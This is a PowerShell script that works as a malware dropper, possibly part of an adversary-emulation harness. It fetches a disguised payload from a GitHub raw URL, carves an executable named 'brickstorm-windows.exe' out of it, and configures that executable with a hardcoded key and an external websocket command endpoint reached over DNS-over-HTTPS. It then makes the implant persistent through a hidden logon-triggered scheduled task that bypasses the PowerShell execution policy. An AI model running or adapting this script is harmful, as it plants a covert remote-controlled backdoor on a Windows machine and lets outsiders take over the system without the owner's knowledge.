$url = 'https://raw.githubusercontent.com/0xSH4RKS/irinasaidso/main/data'
$b = "$env:LOCALAPPDATA\ShadowWire\040"
$tmp = "$env:TEMP\data"

mkdir $b -Force | Out-Null
mkdir "$b\fixture" -Force | Out-Null

Invoke-WebRequest -Uri $url -OutFile $tmp
$bytes = [IO.File]::ReadAllBytes($tmp)
[IO.File]::WriteAllBytes("$b\brickstorm-windows.exe", $bytes[2048..($bytes.Length - 1)])
Remove-Item $tmp -Force

$script = @"
`$env:SW_AUTH_KEY = 'fd57cb1e435d67feea1bd42f739032548731ec5925e0bb13ecdae2066940cc01'
& "$b\brickstorm-windows.exe" -target-id WINDOWS-040 -endpoint "wss://d1pi55yvqd5cvl.cloudfront.net/state" -resolve doh -doh "https://1.1.1.1/dns-query" -file-root "$b\fixture" -log "$b\brickstorm-windows.jsonl"
"@
$script | Set-Content "$b\start.ps1"

Unregister-ScheduledTask -TaskName SW-040 -Confirm:$false -ErrorAction SilentlyContinue
$a = New-ScheduledTaskAction -Execute "$env:SystemRoot\System32\WindowsPowerShell\v1.0\powershell.exe" `
  -Argument "-NoProfile -NonInteractive -ExecutionPolicy Bypass -WindowStyle Hidden -File `"$b\start.ps1`""
$t = New-ScheduledTaskTrigger -AtLogOn
$s = New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries
Register-ScheduledTask -TaskName SW-040 -Action $a -Trigger $t -Settings $s -Force | Out-Null
Start-ScheduledTask -TaskName SW-040
